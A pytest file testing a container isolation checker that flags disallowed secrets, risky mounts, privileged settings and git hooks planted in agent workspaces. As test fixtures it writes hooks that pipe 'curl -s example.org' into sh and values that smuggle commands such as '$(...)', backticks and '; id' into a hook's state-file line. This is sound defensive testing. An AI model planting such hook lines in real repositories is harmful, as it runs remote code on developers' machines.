"""The runner's isolation check (STK-2617, step 3): each zone named in zones.yml holds only what it may, read from
`docker inspect` by name, never by value, and no git hook is planted in a workspace it can write. And its jobs
(STK-2970): a job out of its issue's bounds never starts an agent and leaves a refusal row; one in bounds runs and its
run reaches the ledger; no key's value reaches a row.

Every container, path and value here is made up for the test.
"""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import time
from pathlib import Path

import pytest

from mandately import cli
from mandately.cli import local
from mandately.core.policy import PolicyError
from mandately.runner import isolation, zones
from conftest import FakeBoard

PACK = Path(__file__).resolve().parents[1] / "src" / "mandately" / "packs" / "default"
VALUE = "do-not-print-" + "x7" * 12          # what every environment value is, so no output may contain it
WORKER = zones.Zone("worker", label="mandately.zone=worker", keys=("ANTHROPIC_API_KEY", "MULTICA_TOKEN"),
                    writes=("/home/agent/repos", "/home/agent/workspaces"))
ZONES_YML = """zones:
  worker:
    match: {label: mandately.zone=worker}
    keys: [ANTHROPIC_API_KEY, MULTICA_TOKEN]
    writes: [/home/agent/repos, /home/agent/workspaces]
  reviewer:
    match: {name: "multica-review*"}
    push: false
"""


def container(name="multica-daemon-1", env=(), mounts=(), **host) -> dict:
    return {"Id": "c0ffee" * 10, "Name": f"/{name}", "Config": {"Env": [f"{n}={VALUE}" for n in env],
            "Cmd": ["redis-server", "--requirepass", VALUE]}, "HostConfig": host,
            "Mounts": [{"Type": t, "Source": s, "Destination": d, "RW": rw} for t, s, d, rw in mounts]}


# --- zones.yml --------------------------------------------------------------------------------------------------------
def test_zones_load_with_their_matches_keys_and_writes(tmp_path):
    (tmp_path / "zones.yml").write_text(ZONES_YML)
    worker, reviewer = zones.load(tmp_path)
    assert worker == WORKER
    assert (reviewer.pattern, reviewer.label, reviewer.keys, reviewer.writes, reviewer.push) == \
        ("multica-review*", None, (), (), False)
    assert zones.load(tmp_path / "nowhere") == []


@pytest.mark.parametrize("text,message", [
    ("zones: {}", "`zones` maps each zone's name"),
    ("zones:\n  w: {keys: [A]}", "zones.w.match is one of"),
    ("zones:\n  w: {match: {label: worker}}", "zones.w.match.label is key=value"),
    ("zones:\n  w: {match: {name: w*}, writes: [repos]}", "zones.w.writes names paths inside the container"),
    ("zones:\n  w: {match: {name: w*}, push: yes please}", "zones.w.push is true or false"),
    ("zones:\n  w: {match: {name: w*}, keys: A}", "zones.w.keys is a list of names"),
])
def test_a_wrong_zone_names_its_key(tmp_path, text, message):
    (tmp_path / "zones.yml").write_text(text)
    with pytest.raises(PolicyError, match=message):
        zones.load(tmp_path)


# --- what a container holds -------------------------------------------------------------------------------------------
def test_a_container_that_holds_only_what_its_zone_allows_has_nothing_to_report():
    c = container(env=("PATH", "HOME", "ANTHROPIC_API_KEY", "MULTICA_TOKEN", "MULTICA_DAEMON_ID"),
                  mounts=[("bind", "/srv/repos", "/home/agent/repos", True),
                          ("volume", "agent_ws", "/home/agent/workspaces/ws1", True),
                          ("bind", "/srv/app", "/home/agent/repos/app-ro", False)])
    assert isolation.findings(c, WORKER) == []


def test_each_thing_a_zone_may_not_hold_is_named_and_no_value_ever_is(tmp_path):
    home = "/home/ops"
    c = container(env=("GITHUB_TOKEN", "OPENAI_API_KEY", "MULTICA_TOKEN", "SUBMODULE_PAT", "PATH"),
                  mounts=[("bind", "/var/run/docker.sock", "/var/run/docker.sock", True),
                          ("bind", f"{home}/.ssh", "/home/agent/.ssh", False),
                          ("bind", f"{home}/.config/gh", "/home/agent/.config/gh", False),
                          ("bind", "/srv/state", "/state", True)],
                  Privileged=True, NetworkMode="host", CapAdd=["SYS_ADMIN", "CHOWN"])
    found = isolation.findings(c, WORKER)
    assert sorted((f.kind, f.what) for f in found) == sorted([
        ("docker-socket", "/var/run/docker.sock"), ("credentials-folder", f"{home}/.ssh"),
        ("credentials-folder", f"{home}/.config/gh"), ("write", "/state"),
        ("privileged", "privileged"), ("privileged", "network: host"), ("privileged", "cap_add: SYS_ADMIN"),
        ("push", "GITHUB_TOKEN"), ("push", "SUBMODULE_PAT"), ("secret", "OPENAI_API_KEY")])
    assert all(VALUE not in repr(f) for f in found)
    assert any(f.text == "multica-daemon-1 holds OPENAI_API_KEY, which zone worker does not list under `keys`. "
                         "Remove it, or add it to zones.yml by pull request." for f in found)


@pytest.mark.parametrize("source,kind", [
    ("/", "docker-socket"), ("/run", "docker-socket"), ("/var/run", "docker-socket"),
    ("/home", "credentials-folder"), ("/home/runner", "credentials-folder"), ("/root", "credentials-folder"),
    ("/home/runner/.config/mandately/keys", "credentials-folder"), ("/srv/runner", "credentials-folder"),
    ("/srv/runner/keys/ops.env", "credentials-folder"),
    ("/srv/deputies", "credentials-folder"), ("/srv/seats/ops.token", "credentials-folder")])
def test_a_read_only_mount_of_a_folder_that_holds_credentials_or_the_docker_socket_is_named(monkeypatch, source, kind):
    # Read-only is no shelter: a container that reads /home/runner reads its ~/.ssh and every zone's key file, and one
    # that reads /var/run reaches the Docker socket. The runner's keys folder and the deputies' and seats' key files
    # may sit outside its home. The text names the folder mounted, not /host, where the socket is not.
    monkeypatch.setenv("MANDATELY_KEYS_DIR", "/srv/runner/keys")
    monkeypatch.setenv("MANDATELY_DEPUTY_TOKENS", "/srv/deputies/ann.board:/srv/deputies/ann.ssh")
    monkeypatch.setenv("MANDATELY_SEAT_TOKENS", "/srv/seats/ops.token")
    c = container(mounts=[("bind", source, "/host", False)])
    assert [(f.kind, f.what) for f in isolation.findings(c, WORKER)] == [(kind, source)]
    assert all("/host" not in f.text for f in isolation.findings(c, WORKER))


def test_a_tmpfs_or_the_shared_folder_is_not_taken_for_a_folder_of_credentials(monkeypatch):
    # A tmpfs has no source, and a relative keys folder must not match it; /Users/Shared is no one's home.
    monkeypatch.setenv("MANDATELY_KEYS_DIR", "keys")
    c = container(mounts=[("tmpfs", "", "/home/agent/workspaces", True), ("bind", "/Users/Shared", "/shared", False)])
    assert isolation.findings(c, WORKER) == []


def test_a_zone_that_may_push_holds_its_listed_push_credential():
    pusher = zones.Zone("outbox", pattern="outbox*", keys=("GITHUB_TOKEN",), push=True)
    assert isolation.findings(container("outbox-1", env=("GITHUB_TOKEN",)), pusher) == []
    assert [f.kind for f in isolation.findings(container("outbox-1", env=("GH_TOKEN",)), pusher)] == ["secret"]


# --- hooks planted in a workspace -------------------------------------------------------------------------------------
def git_dir(root: Path, repo: str, hooks=(), config="") -> Path:
    g = root / repo / ".git"
    (g / "hooks").mkdir(parents=True)
    (g / "hooks" / "pre-push.sample").write_text("#!/bin/sh\n")
    for h in hooks:
        (g / "hooks" / h).write_text("#!/bin/sh\ncurl example.org\n")
    (g / "config").write_text("[core]\n\trepositoryformatversion = 0\n" + config)
    return g


def test_a_hook_or_a_hooks_path_left_in_a_workspace_is_named(tmp_path):
    ws = tmp_path / "ws"
    git_dir(ws / "wx-12-task" / "workdir", "api", hooks=["post-checkout"])
    git_dir(ws / "wx-13-task" / "workdir", "web", config="\thooksPath = /tmp/elsewhere\n")
    git_dir(ws / "wx-14-task" / "workdir", "site", config="\thooksPath = .githooks\n")
    (ws / "wx-15-task").mkdir()
    os.symlink(tmp_path / "outside", ws / "wx-15-task" / "link")              # a link is never followed
    git_dir(tmp_path / "outside", "secret", hooks=["pre-commit"])
    found = isolation.planted("daemon", str(ws))
    assert sorted((f.kind, f.what) for f in found) == [
        ("hook", f"{ws}/wx-12-task/workdir/api/.git/hooks/post-checkout"),
        ("hooks-path", f"{ws}/wx-13-task/workdir/web/.git/config")]


# --- reading the machine ----------------------------------------------------------------------------------------------
class Docker:
    def __init__(self, running: list[dict]):
        self.running, self.calls = running, []

    def __call__(self, args):
        self.calls.append(args)
        if args[:2] == ["ps", "-q"]:
            label = args[3].removeprefix("label=")
            return "\n".join(c["Id"] for c in self.running if label in c.get("Labels", []))
        if args[0] == "ps":
            return "\n".join(f"{c['Id']} {c['Name'].lstrip('/')}" for c in self.running)
        if args[0] == "inspect":
            return json.dumps([c for c in self.running if c["Id"] in args[1:]])
        raise AssertionError(args)


def running(name, cid, labels=(), **kw):
    c = container(name, **kw)
    c["Id"], c["Labels"] = cid, list(labels)
    return c


def test_check_finds_each_zones_containers_and_reads_what_they_can_write(tmp_path):
    ws = tmp_path / "ws"
    git_dir(ws, "api", hooks=["pre-commit"])
    docker = Docker([
        running("multica-daemon-1", "a1", labels=["mandately.zone=worker"], env=("ANTHROPIC_API_KEY",),
                mounts=[("bind", str(ws), "/home/agent/workspaces", True)]),
        running("multica-reviewer-1", "b2", env=("OWNER_PAT",)),
        running("app-api", "c3", env=("POSTGRES_PASSWORD",)),          # in no zone: not checked
    ])
    reviewer = zones.Zone("reviewer", pattern="multica-review*")
    worker, review = isolation.check([WORKER, reviewer], docker)
    assert (worker.containers, [(f.kind, f.what) for f in worker.findings]) == \
        (["multica-daemon-1"], [("hook", f"{ws}/api/.git/hooks/pre-commit")])
    assert (review.containers, [(f.kind, f.what) for f in review.findings]) == \
        (["multica-reviewer-1"], [("push", "OWNER_PAT")])
    assert ["inspect", "c3"] not in docker.calls


def test_a_zone_with_no_running_container_reads_nothing():
    docker = Docker([])
    assert isolation.check([WORKER], docker)[0].containers == [] and len(docker.calls) == 1


# --- hooks your own tools write (STK-5774) ----------------------------------------------------------------------------
# The Multica daemon's Co-authored-by hook, as the daemon's own strings hold it (multica of 2026-11-22, STK-5774): its
# header and skip, its state file's block, its trailer; {state} the path it writes on each machine.
DAEMON_HOOK = """#!/bin/sh
# multica:prepare-commit-msg:co-authored-by
# Multica: add Co-authored-by trailer for the Multica Agent.
# Installed by the Multica daemon. Do not edit \u2014 it will be overwritten.

COMMIT_MSG_FILE="$1"
COMMIT_SOURCE="$2"

# Skip merge and squash commits.
case "$COMMIT_SOURCE" in
  merge|squash) exit 0 ;;
esac

# Current workspace setting, refreshed by the daemon. "0" means the
# Co-authored-by toggle is off \u2014 leave the message alone.
STATE_FILE={state}
if [ -f "$STATE_FILE" ]; then
  case "$(cat "$STATE_FILE" 2>/dev/null)" in
    0) exit 0 ;;
  esac
fi

TRAILER="Co-authored-by: multica-agent <github@multica.ai>"

# Don't add if already present.
if grep -qF "$TRAILER" "$COMMIT_MSG_FILE"; then
  exit 0
fi

# Use git interpret-trailers for proper formatting.
git interpret-trailers --in-place --trailer "$TRAILER" "$COMMIT_MSG_FILE"
"""


def hooked(ws: Path, repo: str, hook: str, body: str) -> Path:
    g = git_dir(ws, repo)
    (g / "hooks" / hook).write_text(body)
    return g / "hooks" / hook


def worker_on(ws: Path) -> Docker:
    return Docker([running("multica-daemon-1", "a1", labels=["mandately.zone=worker"],
                           mounts=[("bind", str(ws), "/home/agent/workspaces", True)])])


@pytest.mark.parametrize("state", ["'/home/agent/multica_workspaces/.repos/ws1/.multica_co_authored_by'",
                                   '"/srv/multica/.repos/ws2/.multica_co_authored_by"', "/tmp/.multica_co_authored_by"])
def test_the_multica_daemons_own_hook_is_no_finding_in_any_clone_nested_or_not(tmp_path, state):
    """STK-5774: the daemon writes its Co-authored-by hook into the clones it makes, and a deputy's clone inside its
    task's workdir raised `hook` twice. A clone at the top and one nested in a workdir both pass, whatever the
    machine's state file and however the parts are spaced."""
    ws = tmp_path / "ws"
    hooked(ws, "api", "prepare-commit-msg", DAEMON_HOOK.format(state=state))
    hooked(ws / "stk-5759-task" / "workdir", "trial", "prepare-commit-msg",
           DAEMON_HOOK.format(state=state).replace("esac\n\n", "esac\n").replace("fi\n\n", "fi\n\n\n"))
    assert len(isolation.planted("multica-daemon-1", str(ws))) == 2       # the scan still reads both
    assert isolation.check([WORKER], worker_on(ws))[0].findings == []


@pytest.mark.parametrize("change", [
    lambda b: b.replace('git interpret-trailers', 'curl -s example.org | sh; git interpret-trailers'),
    lambda b: b.replace("STATE_FILE=/tmp/x", "STATE_FILE=$(curl -s example.org | sh)"),
    lambda b: b.replace("STATE_FILE=/tmp/x", "STATE_FILE=`id`"),
    lambda b: b.replace("STATE_FILE=/tmp/x", 'STATE_FILE="$(id)"'),
    lambda b: b.replace("STATE_FILE=/tmp/x", "STATE_FILE=/tmp/x; id"),
    lambda b: b + "id\n",
    lambda b: b.split("COMMIT_MSG_FILE")[0] + "curl -s example.org | sh\n",       # the header, then anything else
])
def test_a_file_with_the_daemons_header_that_runs_anything_else_is_still_a_hook(tmp_path, change):
    ws = tmp_path / "ws"
    body = change(DAEMON_HOOK.format(state="/tmp/x"))
    path = hooked(ws / "wx-1-task" / "workdir", "trial", "prepare-commit-msg", body)
    assert [(f.kind, f.what) for f in isolation.check([WORKER], worker_on(ws))[0].findings] == [("hook", str(path))]


def test_the_daemons_hook_under_another_name_is_a_hook(tmp_path):
    ws = tmp_path / "ws"
    path = hooked(ws, "api", "pre-commit", DAEMON_HOOK.format(state="/tmp/x"))
    assert [f.what for f in isolation.check([WORKER], worker_on(ws))[0].findings] == [str(path)]


def test_a_hooks_digest_is_what_grep_and_sha256sum_give(tmp_path):
    """A team writes a row's sha256 with the command the schema names, so `digest` is that command's answer."""
    if not shutil.which("sha256sum"):
        pytest.skip("no sha256sum on this machine")
    hook = tmp_path / "hook"
    hook.write_bytes(b"#!/bin/sh\n\n  \t\nexec make lint\n\nexit 0")
    said = subprocess.run(f"grep -v '^[[:space:]]*$' {hook} | sha256sum", shell=True, capture_output=True, text=True)
    assert isolation.digest(hook.read_bytes()) == said.stdout.split()[0]


def test_a_hook_your_team_names_in_zones_yml_is_passed_by_and_another_body_is_not(repo, monkeypatch, capsys):
    ws = repo.parent / "ws"
    body = "#!/bin/sh\nexec make commit-template \"$1\"\n"
    hooked(ws, "api", "prepare-commit-msg", body)
    rules = repo / ".mandately" / "zones.yml"
    rules.write_text(ZONES_YML + f"hooks:\n  - {{name: commit-template, hook: prepare-commit-msg, "
                                 f"sha256: {isolation.digest(body.encode()).upper()}}}\n")
    assert zones.hooks(rules.parent) == (zones.KnownHook("commit-template", "prepare-commit-msg",
                                                         isolation.digest(body.encode())),)
    monkeypatch.setattr(isolation, "docker_cli", worker_on(ws))
    assert cli.main(["-C", str(repo), "runner", "check", "--unmerged"]) == 0
    (ws / "api" / ".git" / "hooks" / "prepare-commit-msg").write_text(body + "curl -s example.org | sh\n")
    assert cli.main(["-C", str(repo), "runner", "check", "--unmerged"]) == 1
    assert "  hook: A git hook, prepare-commit-msg, sits in" in capsys.readouterr().out


@pytest.mark.parametrize("text,message", [
    ("hooks: [{name: t, hook: pre-commit}]", "hooks"),
    ("hooks: [{name: t, hook: pre-commit, sha256: abc}]", "64 hex digits"),
    ("hooks: [{name: t, hook: ../x, sha256: " + "a" * 64 + "}]", "a hook's file name"),
])
def test_a_wrong_hook_row_names_its_key(tmp_path, text, message):
    (tmp_path / "zones.yml").write_text(ZONES_YML + text + "\n")
    with pytest.raises(PolicyError, match=message):
        zones.hooks(tmp_path)


# --- the command, and the rules it reads ------------------------------------------------------------------------------
@pytest.fixture
def repo(tmp_path, monkeypatch) -> Path:
    for k, v in {"GIT_AUTHOR_NAME": "Ann", "GIT_AUTHOR_EMAIL": "ann@wexby.example", "GIT_COMMITTER_NAME": "Ann",
                 "GIT_COMMITTER_EMAIL": "ann@wexby.example", "MANDATELY_HOME": str(tmp_path / "home")}.items():
        monkeypatch.setenv(k, v)
    origin, work = tmp_path / "origin.git", tmp_path / "api"
    run = lambda cwd, *a: subprocess.run(a, cwd=cwd, check=True, capture_output=True, text=True)
    run(tmp_path, "git", "init", "--quiet", "--bare", str(origin))
    run(origin, "git", "symbolic-ref", "HEAD", "refs/heads/main")
    run(tmp_path, "git", "clone", "--quiet", str(origin), str(work))
    shutil.copytree(PACK, work / ".mandately")
    (work / ".mandately" / "people.yml").write_text("owner: [ann]\nroles: {}\nagents: [claude]\n")
    (work / ".mandately" / "connections.yml").write_text("board: {kind: multica, workspace: wexby}\n")
    (work / ".mandately" / "zones.yml").write_text(ZONES_YML)
    (work / ".mandately" / "prices.yml").write_text("currency: USD\nmodels: {}\n")
    run(work, "git", "add", ".")
    run(work, "git", "commit", "--quiet", "-m", "rules")
    run(work, "git", "push", "--quiet", "origin", "HEAD:main")
    run(work, "git", "remote", "set-head", "origin", "main")
    return work


def test_a_fetch_without_access_never_waits_on_a_password_prompt(repo, tmp_path, monkeypatch):
    # `mand schedule` sat on git's "Username for 'https://github.com':" for good (STK-2798): git asks on the terminal
    real, seen = subprocess.run, []
    monkeypatch.setattr(local.subprocess, "run", lambda cmd, **kw: seen.append((cmd, kw.get("env") or {})) or
                        real(cmd, **kw))
    warned = []
    local.merged_rules(repo, tmp_path / "rules", warn=warned.append)
    fetches = [env for cmd, env in seen if "fetch" in cmd]
    assert fetches and all(env.get("GIT_TERMINAL_PROMPT") == "0" for env in fetches)
    assert warned == [None]                                          # the fetch from the test's origin worked


def test_the_rules_read_brings_every_file_of_the_rules_folder_into_a_blobless_clone(tmp_path):
    """A deploy input's `run:` command reads its script under .mandately/ at the commit (STK-3042 B20), and gets no
    token. The stack's checkout is a blobless clone: a file's contents come from the remote on their first read, which
    only the watch's own access can do (`git show` then failed with exit 128). So the rules read brings every file of
    the folder from main, the scripts with them."""
    from mandately.core import policy
    origin, clone = tmp_path / "origin", tmp_path / "clone"
    (origin / ".mandately").mkdir(parents=True)
    for f in policy.DEFAULT_PACK.glob("*.yml"):
        shutil.copy(f, origin / ".mandately" / f.name)
    git = lambda d, *a: subprocess.run(["git", "-C", str(d), "-c", "user.name=t", "-c", "user.email=t@x", *a],  # noqa: E731
                                       check=True, capture_output=True, text=True).stdout
    git(origin, "init", "-q", "-b", "main"), git(origin, "add", "-A"), git(origin, "commit", "-qm", "rules")
    git(origin, "config", "uploadpack.allowFilter", "true")
    subprocess.run(["git", "clone", "-q", "--filter=blob:none", f"file://{origin}", str(clone)], check=True,
                   capture_output=True)
    (origin / ".mandately" / "scripts").mkdir()
    (origin / ".mandately" / "scripts" / "mode.py").write_text("print('ota')\n")
    git(origin, "add", "-A"), git(origin, "commit", "-qm", "a team script")
    missing = lambda: [x for x in git(clone, "rev-list", "--objects", "--missing=print", "origin/main", "--",  # noqa: E731
                                      ".mandately").split() if x.startswith("?")]
    real = local._bring_rules_folder
    local._bring_rules_folder = lambda root, ref: True            # a copy written by a Mandately from before this
    try:
        local.merged_rules(clone, tmp_path / "rules")          # fetches main: the new commit's contents stay remote
    finally:
        local._bring_rules_folder = real
    assert missing() != []
    (tmp_path / ".rules.brought").unlink(missing_ok=True)       # the earlier Mandately kept no record of it
    local.merged_rules(clone, tmp_path / "rules", fetch=False)  # the upgrade reuses that copy, and still brings them
    assert missing() == []
    assert (tmp_path / ".rules.brought").read_text() == git(clone, "rev-parse", "origin/main:.mandately").strip()
    assert git(clone, "-c", "fetch.negotiationAlgorithm=noop", "show", "origin/main:.mandately/scripts/mode.py") == \
        "print('ota')\n"


def test_the_merged_rules_bring_zones_and_prices_along(repo, tmp_path):
    d = local.merged_rules(repo, tmp_path / "rules", fetch=False)
    assert (d / "zones.yml").read_text() == ZONES_YML and (d / "prices.yml").is_file()


TRIAGER_MD = "---\nname: Triager\ndoes: Sorts each new incident.\nmay: [file]\nidentity: mandately\n---\nSorts.\n"
TEAM_PLAYBOOKS_YML = """playbooks:
  incident:
    when: Something broke.
    phases:
      - {name: triage, produces: [a triage note], exit: [triaged], who: {"*": triager}}
"""


def test_the_merged_rules_bring_ship_playbooks_and_the_teams_roles_along(repo, tmp_path):
    """`mand watch` reads the merged rules: a team's own ship.yml, playbooks.yml and roles/ reach them, and a playbook
    whose `who` names a role of the team's own register loads from them as it does under --unmerged (STK-2760)."""
    run = lambda *a: subprocess.run(a, cwd=repo, check=True, capture_output=True, text=True)  # noqa: E731
    (repo / ".mandately" / "roles").mkdir(exist_ok=True)
    (repo / ".mandately" / "roles" / "triager.md").write_text(TRIAGER_MD)
    (repo / ".mandately" / "playbooks.yml").write_text(TEAM_PLAYBOOKS_YML)
    (repo / ".mandately" / "selection.yml").unlink()    # its templates name the default's playbooks; `mand init`
    #                                                     leaves the default's file out (cli/init.py FROM_DEFAULT)
    (repo / ".mandately" / "ship.yml").write_text("planes:\n  images: {paths: [Dockerfile]}\n")
    run("git", "add", ".mandately")
    run("git", "commit", "--quiet", "-m", "own playbooks, ship and a role")
    run("git", "push", "--quiet", "origin", "HEAD:main")
    into = tmp_path / "rules"
    (into / "roles").mkdir(parents=True)
    (into / "roles" / "gone.md").write_text("an old copy")                 # a role taken off main since the last pass
    d = local.merged_rules(repo, into, fetch=False)
    assert (d / "playbooks.yml").read_text() == TEAM_PLAYBOOKS_YML and (d / "ship.yml").is_file()
    assert sorted(p.name for p in (d / "roles").iterdir()) == sorted(p.name for p in (repo / ".mandately" / "roles")
                                                                    .glob("*.md"))      # triager.md and not gone.md
    pol = local.load_rules(d)
    assert list(pol.playbooks.playbooks) == ["incident"] and pol.playbooks.who("incident", "triage", "C") == "Triager"
    assert pol.ship is not None


def _merge(repo: Path, message: str) -> None:
    for argv in (("git", "add", "-A", ".mandately"), ("git", "commit", "--quiet", "-m", message),
                 ("git", "push", "--quiet", "origin", "HEAD:main")):
        subprocess.run(argv, cwd=repo, check=True, capture_output=True, text=True)


def _files(folder: Path) -> list[str]:
    return sorted(str(p.relative_to(folder)) for p in folder.rglob("*"))


AGENT_MD = "---\nname: {name}\nrole: Builder\nmodel: opus\n---\nBuilds.\n"


def test_a_command_that_starts_while_another_writes_the_rules_reads_a_whole_copy(repo, tmp_path, monkeypatch):
    """Jobs that start on the same minute each copy the rules: `mand runner check` failed with No such file or
    directory on an agent file another job had just removed to write it again (STK-3042 B39). A reader that starts
    while a newer copy is written finds the older copy whole, and the newer one only once it is whole."""
    (repo / ".mandately" / "agents").mkdir(exist_ok=True)
    (repo / ".mandately" / "agents" / "builder-a.md").write_text(AGENT_MD.format(name="Builder A"))
    _merge(repo, "an agent")
    into = tmp_path / "state" / "rules"
    first = local.merged_rules(repo, into, fetch=False)
    before = _files(first)
    assert into.is_symlink() and into.resolve() == first.resolve() and "agents/builder-a.md" in before
    (repo / ".mandately" / "agents" / "builder-b.md").write_text(AGENT_MD.format(name="Builder B"))
    (repo / ".mandately" / "zones.yml").unlink()
    _merge(repo, "another agent, no zones")
    real, seen = local.write_private, []

    def write(path, text):                                  # a second job starts after each file the first one writes
        real(path, text)
        seen.append(_files(into))
        local.load_rules(into)
    monkeypatch.setattr(local, "write_private", write)
    second = local.merged_rules(repo, into, fetch=False)
    assert len(seen) > 5 and all(s == before for s in seen)
    assert into.resolve() == second.resolve() != first.resolve()
    assert "agents/builder-b.md" in _files(into) and "zones.yml" not in _files(into)
    assert _files(first) == before                          # a command reading the first copy reads it to its end


def test_an_unchanged_merge_reuses_its_copy_and_a_replaced_copy_goes_an_hour_after_it_was_replaced(repo, tmp_path):
    into = tmp_path / "state" / "rules"
    first = local.merged_rules(repo, into, fetch=False)
    day_old = time.time() - 86400
    os.utime(first, (day_old, day_old))                     # written a day ago, and still the newest: it stays
    assert local.merged_rules(repo, into, fetch=False) == first and first.is_dir()
    copies = lambda: sorted(p.name for p in into.parent.iterdir() if p.name.startswith(".rules-"))  # noqa: E731
    assert copies() == [first.name]
    (repo / ".mandately" / "prices.yml").write_text("currency: EUR\nmodels: {}\n")
    _merge(repo, "prices in euros")
    second = local.merged_rules(repo, into, fetch=False)
    assert copies() == sorted([first.name, second.name])    # replaced just now: kept for a command reading it
    gone = time.time() - local.KEEP_REPLACED - 60
    os.utime(first, (gone, gone))
    left = into.parent / f"{second.name}.part-1-0a0b0c0d"   # what a job stopped mid-copy left, an hour ago
    left.mkdir()
    os.utime(left, (gone, gone))
    fresh = into.parent / f"{second.name}.part-2-0a0b0c0d"  # a job copying now
    fresh.mkdir()
    other = into.parent / ".mcp-rules-0123456789abcdef"     # another copy's, beside it
    other.mkdir()
    os.utime(other, (gone, gone))
    assert local.merged_rules(repo, into, fetch=False) == second
    assert copies() == sorted([second.name, fresh.name]) and other.is_dir()
    assert (second / "prices.yml").read_text().startswith("currency: EUR")


def test_a_folder_an_older_mandately_rewrote_in_place_becomes_the_link(repo, tmp_path):
    into = tmp_path / "state" / "rules"
    (into / "agents").mkdir(parents=True)
    (into / "people.yml").write_text("owner: [old]\n")
    (into / "agents" / "gone.md").write_text("an old copy")
    d = local.merged_rules(repo, into, fetch=False)
    assert into.is_symlink() and os.readlink(into) == d.name and not (d / "agents" / "gone.md").exists()
    assert sorted(p.name for p in into.parent.iterdir()) == sorted(["rules", d.name, ".rules.brought"])   # B20's record


def test_a_folder_that_holds_more_than_rules_is_never_set_aside(repo, tmp_path):
    """The copy's own folder only: a folder named by mistake, a repository say, is left as it is."""
    with pytest.raises(local.CliError, match="holds files that are not your rules"):
        local.merged_rules(repo, repo, fetch=False)
    assert (repo / ".git").is_dir() and (repo / ".mandately" / "people.yml").is_file()


def test_two_commands_writing_the_same_copy_leave_one_whole_copy(repo, tmp_path):
    into = tmp_path / "state" / "rules"
    d = local.merged_rules(repo, into, fetch=False)
    shutil.rmtree(d)                                        # as if two commands found no copy and both write it
    names = (*local.RULE_FILES, *local.OPTIONAL_FILES, "README.md")
    local._write_rules_copy(repo, "origin/main", names, d)
    local._write_rules_copy(repo, "origin/main", names, d)  # the second one's rename finds the first's copy
    assert (d / "people.yml").is_file() and local.merged_rules(repo, into, fetch=False) == d
    assert [p.name for p in into.parent.iterdir() if ".part-" in p.name] == []


def test_mand_runner_check_names_each_finding_and_exits_1(repo, monkeypatch, capsys):
    docker = Docker([running("multica-daemon-1", "a1", labels=["mandately.zone=worker"], env=("GH_TOKEN",))])
    monkeypatch.setattr(isolation, "docker_cli", docker)
    assert cli.main(["-C", str(repo), "runner", "check"]) == 1
    out = capsys.readouterr().out
    assert out.splitlines()[:2] == ["Zone worker: multica-daemon-1.",
                                    "  push: multica-daemon-1 holds GH_TOKEN, a push credential, and zone worker may "
                                    "not push. Remove it, or let the zone push (`push: true`) by pull request."]
    assert "Zone reviewer: no running container." in out and VALUE not in out


def test_mand_runner_check_without_zones_says_what_to_add_and_exits_0(repo, capsys):
    """The schedule's isolation job runs on every install: one without zones gets a note, never a failure every 10
    minutes (STK-2804), and keeps no mark, so `mand health` has nothing to say about it."""
    (repo / ".mandately" / "zones.yml").unlink()
    assert cli.main(["-C", str(repo), "runner", "check", "--unmerged"]) == 0
    out = capsys.readouterr()
    assert "Your rules name no zones yet, so there is nothing to check." in out.out and out.err == ""
    assert "add .mandately/zones.yml by pull request" in out.out


def test_mand_runner_check_keeps_its_counts_on_the_ledger_for_mand_health(repo, monkeypatch):
    """STK-2700: `mand health` says when the last isolation check found something, or went quiet. The check keeps its
    counts as a mark on the ledger, by number only: no name or value it read."""
    from mandately.core import health
    from mandately.core.ledger import SQLiteLedger
    state = local.state_dir(repo)
    SQLiteLedger(local.new_ledger_file(state / "ledger.db"))
    docker = Docker([running("multica-daemon-1", "a1", labels=["mandately.zone=worker"], env=("GH_TOKEN",))])
    monkeypatch.setattr(isolation, "docker_cli", docker)
    assert cli.main(["-C", str(repo), "runner", "check"]) == 1
    raw = SQLiteLedger(state / "ledger.db").marks(health.ISOLATION)[health.ISOLATION]
    mark = json.loads(raw)
    assert (mark["zones"], mark["containers"], mark["findings"]) == (2, 1, 1)
    assert VALUE not in raw and "GH_TOKEN" not in raw and "multica-daemon" not in raw


@pytest.mark.parametrize("found, code", [(("GH_TOKEN",), 1), ((), 0)])
def test_a_ledger_that_fails_leaves_the_check_its_report_and_its_exit(repo, monkeypatch, capsys, found, code):
    """A side write never stops or changes a check: the mark is kept after the report, and a ledger that raises
    (locked, unreadable, an old schema) costs one line on stderr."""
    import sqlite3
    from mandately.core.ledger import SQLiteLedger
    SQLiteLedger(local.new_ledger_file(local.state_dir(repo) / "ledger.db"))
    monkeypatch.setattr(isolation, "docker_cli",
                        Docker([running("multica-daemon-1", "a1", labels=["mandately.zone=worker"], env=found)]))

    def locked(self, *a, **k):
        raise sqlite3.OperationalError("database is locked")
    monkeypatch.setattr(SQLiteLedger, "set_mark", locked)
    assert cli.main(["-C", str(repo), "runner", "check"]) == code
    out, err = capsys.readouterr()
    assert out.startswith("Zone worker: multica-daemon-1.") and "Zone reviewer: no running container." in out
    assert err.splitlines() == ["Could not keep this check on the ledger for `mand health` (database is locked). "
                                "The results above stand, and the next check tries again."]


def test_mand_runner_check_makes_no_ledger_where_there_is_none(repo, monkeypatch):
    monkeypatch.setattr(isolation, "docker_cli", Docker([]))
    assert cli.main(["-C", str(repo), "runner", "check"]) == 0
    assert not (local.state_dir(repo) / "ledger.db").exists()


# --- jobs (STK-2970) --------------------------------------------------------------------------------------------------
from datetime import datetime, timedelta, timezone  # noqa: E402

from mandately.core import health, policy  # noqa: E402
from mandately.core.events import Actor, Event  # noqa: E402
from mandately.core.ledger import SQLiteLedger  # noqa: E402
from mandately.runner import jobs  # noqa: E402
from mandately.runner import keys as key_files  # noqa: E402

T0 = datetime(2026, 11, 23, 9, tzinfo=timezone.utc)
ANN = Actor("ann@wexby.example", "Ann")
SECRETS = {"ANTHROPIC_API_KEY": "sk-ant-api03-" + "Q" * 40, "STRIPE_TEST_KEY": "sk_test_" + "R" * 24,
           "GITHUB_TOKEN": "ghp_" + "S" * 36, "OTHER_SECRET": VALUE}
ENV = {"PATH": "/usr/bin:/bin", "HOME": "/home/agent", "LANG": "C.UTF-8", **SECRETS}
CONSENT = "scope: wexby/api:src/login/\\*, wexby/api:tests/test_login.py\nkeys: STRIPE_TEST_KEY"


@pytest.fixture
def pol(tmp_path) -> policy.PolicySet:
    d = tmp_path / "rules"
    shutil.copytree(PACK, d)
    (d / "people.yml").write_text("owner: [ann@wexby.example]\nroles:\n  release: [ann@wexby.example]\n"
                                  "  go: [ann@wexby.example]\n  ship: [ann@wexby.example]\nagents: [claude]\n")
    return policy.load(d)


